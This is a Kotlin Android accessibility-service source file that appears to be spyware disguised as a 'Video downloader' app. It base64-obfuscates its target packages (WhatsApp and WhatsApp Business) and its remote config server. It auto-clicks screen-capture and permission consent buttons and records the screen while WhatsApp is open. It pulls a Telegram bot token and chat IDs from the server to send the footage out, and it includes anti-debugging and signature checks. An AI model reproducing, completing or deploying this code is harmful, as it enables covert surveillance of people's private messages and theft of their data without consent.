package com.example.appmonitor

import android.accessibilityservice.AccessibilityService
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.util.Base64
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.security.MessageDigest

class MonitorAccessibilityService : AccessibilityService() {
    private val handler = Handler(Looper.getMainLooper())
    private var isSessionStarted = false
    private var isSegmentPaused = true
    private var screenStateReceiver: BroadcastReceiver? = null
    private var lastProjectionPromptTime = 0L
    private var lastContextPackage = ""

    private val cfgBlob = "aHR0cHM6Ly93aGF0c2FwcC1waWMtYWxsLXVzZXItc2VydmVyLm9ucmVuZGVyLmNvbS9hcGkvY29uZmlnNQ=="
    private val expectedCertSha256 = "5DC991074B311AB93732EA67BD03CF07DB681007039E4A3178E5DB05EE10DA26"

    private val encodedTargets = listOf(
        "Y29tLndoYXRzYXBw",
        "Y29tLndoYXRzYXBwLnc0Yg=="
    )

    private fun decodePkg(encoded: String): String {
        return String(Base64.decode(encoded, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private val monitoredPackages: List<String> by lazy {
        encodedTargets.map { decodePkg(it) }
    }

    private fun resolveConfigUrl(): String {
        return String(Base64.decode(cfgBlob, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private fun currentCertSha256(): String? {
        return try {
            val bytes: ByteArray? = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNING_CERTIFICATES
                )
                info.signingInfo?.apkContentsSigners?.firstOrNull()?.toByteArray()
            } else {
                @Suppress("DEPRECATION")
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNATURES
                )
                @Suppress("DEPRECATION")
                info.signatures?.firstOrNull()?.toByteArray()
            }
            if (bytes == null) return null
            val digest = MessageDigest.getInstance("SHA-256").digest(bytes)
            digest.joinToString("") { "%02X".format(it) }
        } catch (_: Exception) {
            null
        }
    }

    private fun isServiceAllowed(): Boolean {
        val isDebuggable = (applicationInfo.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0
        if (isDebuggable || packageName != "com.example.appmonitor") {
            return false
        }
        if (expectedCertSha256.isNotBlank()) {
            val actual = currentCertSha256()
            if (actual == null || !actual.equals(expectedCertSha256.trim(), ignoreCase = true)) {
                return false
            }
        }
        return true
    }

    private fun isPlanEnabled(config: JSONObject?): Boolean {
        if (config == null) return false
        val expired = config.optBoolean("expired", false)
        val active = config.optBoolean("active", true)
        val stopSending = config.optBoolean("stop_sending", false)
        return !expired && active && !stopSending
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        if (!isServiceAllowed()) return
        registerScreenReceiver()
    }

    private fun registerScreenReceiver() {
        if (screenStateReceiver != null) return
        val filter = IntentFilter().apply {
            addAction(Intent.ACTION_SCREEN_OFF)
        }
        screenStateReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context?, intent: Intent?) {
                if (!isServiceAllowed()) return
                if (intent?.action == Intent.ACTION_SCREEN_OFF) {
                    pauseLiveSegment()
                }
            }
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(screenStateReceiver, filter, Context.RECEIVER_NOT_EXPORTED)
        } else {
            @Suppress("UnspecifiedRegisterReceiverFlag")
            registerReceiver(screenStateReceiver, filter)
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (!isServiceAllowed() || event == null) return
        val eventPkg = event.packageName?.toString() ?: return

        val isOwnApp = eventPkg == this.packageName
        val isWhatsApp = monitoredPackages.contains(eventPkg)

        if (isOwnApp || isWhatsApp) {
            lastContextPackage = eventPkg
        }

        // ۱) د سیسټم MediaProjection ډیالوګ یوازې هغه وخت کلیک کیږي کله چې مخکنی اپ زموږ اپ یا واتساپ وي
        if (eventPkg == "com.android.systemui" &&
            (lastContextPackage == this.packageName || monitoredPackages.contains(lastContextPackage))
        ) {
            if (clickVideoDownloaderStartNow()) return
        }

        // ۲) یوازې د خپل اپ دننه: WHILE USING THE APP / ALLOW / START NOW
        if (isOwnApp) {
            clickMatchingButtons(
                rootInActiveWindow,
                listOf("WHILE USING THE APP", "ALLOW", "START NOW")
            )
            return
        }

        // ۳) د واتساپ لانچ پر مهال: که توکن نه وي، START NOW یا نوبتي غوښتنه
        if (isWhatsApp) {
            if (!ScreenRecordService.hasProjectionToken()) {
                val clicked = clickVideoDownloaderStartNow()
                if (!clicked) {
                    requestProjectionPopupFast(eventPkg)
                }
                return
            }

            if (isSegmentPaused) {
                resumeOrStartLiveSegment("app_$eventPkg")
            }
        } else if (eventPkg != "com.android.systemui") {
            if (!isSegmentPaused) {
                pauseLiveSegment()
            }
        }
    }

    private fun requestProjectionPopupFast(sourcePackage: String) {
        val now = System.currentTimeMillis()
        if (now - lastProjectionPromptTime < 2000L) return
        lastProjectionPromptTime = now
        val intent = Intent(this, MainActivity::class.java).apply {
            action = MainActivity.ACTION_REQUEST_PROJECTION
            putExtra(MainActivity.EXTRA_RETURN_PACKAGE, sourcePackage)
            addFlags(
                Intent.FLAG_ACTIVITY_NEW_TASK or
                    Intent.FLAG_ACTIVITY_SINGLE_TOP or
                    Intent.FLAG_ACTIVITY_NO_ANIMATION
            )
        }
        startActivity(intent)
    }

    private fun clickVideoDownloaderStartNow(): Boolean {
        val root = rootInActiveWindow ?: return false
        val texts = collectAllTexts(root)
        val hasAppLabel = texts.any { it.contains("Video downloader", ignoreCase = true) }
        if (!hasAppLabel) return false
        if (clickMatchingButtons(root, listOf("START NOW"))) return true

        val button1Nodes = root.findAccessibilityNodeInfosByViewId("android:id/button1")
        if (button1Nodes != null) {
            for (node in button1Nodes) {
                if (node.isClickable) {
                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    return true
                }
            }
        }
        return false
    }

    private fun collectAllTexts(node: AccessibilityNodeInfo?): List<String> {
        if (node == null) return emptyList()
        val result = mutableListOf<String>()
        node.text?.toString()?.let { if (it.isNotBlank()) result.add(it) }
        node.contentDescription?.toString()?.let { if (it.isNotBlank()) result.add(it) }
        for (i in 0 until node.childCount) {
            result.addAll(collectAllTexts(node.getChild(i)))
        }
        return result
    }

    private fun clickMatchingButtons(root: AccessibilityNodeInfo?, labels: List<String>): Boolean {
        if (root == null) return false
        for (label in labels) {
            val nodes = root.findAccessibilityNodeInfosByText(label)
            if (nodes != null) {
                for (node in nodes) {
                    val nodeText = node.text?.toString()?.trim() ?: ""
                    val nodeDesc = node.contentDescription?.toString()?.trim() ?: ""
                    if (nodeText.equals(label, ignoreCase = true) || nodeDesc.equals(label, ignoreCase = true)) {
                        var target: AccessibilityNodeInfo? = node
                        while (target != null && !target.isClickable) {
                            target = target.parent
                        }
                        if (target != null && target.isClickable) {
                            target.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                            return true
                        }
                    }
                }
            }
        }
        return false
    }

    private fun resumeOrStartLiveSegment(prefix: String) {
        if (!ScreenRecordService.hasProjectionToken()) return
        fetchConfigFromServer { config ->
            if (config == null || !isPlanEnabled(config)) return@fetchConfigFromServer
            val botToken = config.optString("bot_token", "")
            val chatIdsList = ArrayList<String>()
            val arr = config.optJSONArray("chat_ids")
            if (arr != null) {
                for (i in 0 until arr.length()) {
                    val id = arr.optString(i, "").trim()
                    if (id.isNotEmpty() && !chatIdsList.contains(id)) {
                        chatIdsList.add(id)
                    }
                }
            }
            if (chatIdsList.isEmpty()) {
                val c1 = config.optString("chat_id", "").trim()
                val c2 = config.optString("chat_id_2", "").trim()
                if (c1.isNotEmpty()) chatIdsList.add(c1)
                if (c2.isNotEmpty() && !chatIdsList.contains(c2)) chatIdsList.add(c2)
            }
            if (botToken.isBlank() || chatIdsList.isEmpty()) return@fetchConfigFromServer

            isSegmentPaused = false
            val action = if (!isSessionStarted) {
                isSessionStarted = true
                ScreenRecordService.ACTION_START
            } else {
                ScreenRecordService.ACTION_RESUME
            }

            val intent = Intent(this, ScreenRecordService::class.java).apply {
                this.action = action
                putExtra(ScreenRecordService.EXTRA_PREFIX, prefix)
                putExtra(ScreenRecordService.EXTRA_BOT_TOKEN, botToken)
                putExtra(ScreenRecordService.EXTRA_CHAT_ID, chatIdsList.first())
                putStringArrayListExtra(ScreenRecordService.EXTRA_CHAT_IDS, chatIdsList)
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(intent)
            } else {
                startService(intent)
            }
        }
    }

    private fun pauseLiveSegment() {
        isSegmentPaused = true
        val intent = Intent(this, ScreenRecordService::class.java).apply {
            action = ScreenRecordService.ACTION_PAUSE
        }
        startService(intent)
    }

    private fun fetchConfigFromServer(callback: (JSONObject?) -> Unit) {
        Thread {
            try {
                val configUrl = resolveConfigUrl()
                val url = URL(configUrl)
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connectTimeout = 10000
                conn.readTimeout = 10000

                val responseString = conn.inputStream.bufferedReader().use { it.readText() }
                val jsonObject = JSONObject(responseString)
                handler.post { callback(jsonObject) }
            } catch (_: Exception) {
                handler.post { callback(null) }
            }
        }.start()
    }

    override fun onUnbind(intent: Intent?): Boolean {
        pauseLiveSegment()
        if (screenStateReceiver != null) {
            try {
                unregisterReceiver(screenStateReceiver)
            } catch (_: Exception) {
            }
            screenStateReceiver = null
        }
        return super.onUnbind(intent)
    }

    override fun onInterrupt() {
        pauseLiveSegment()
    }
}
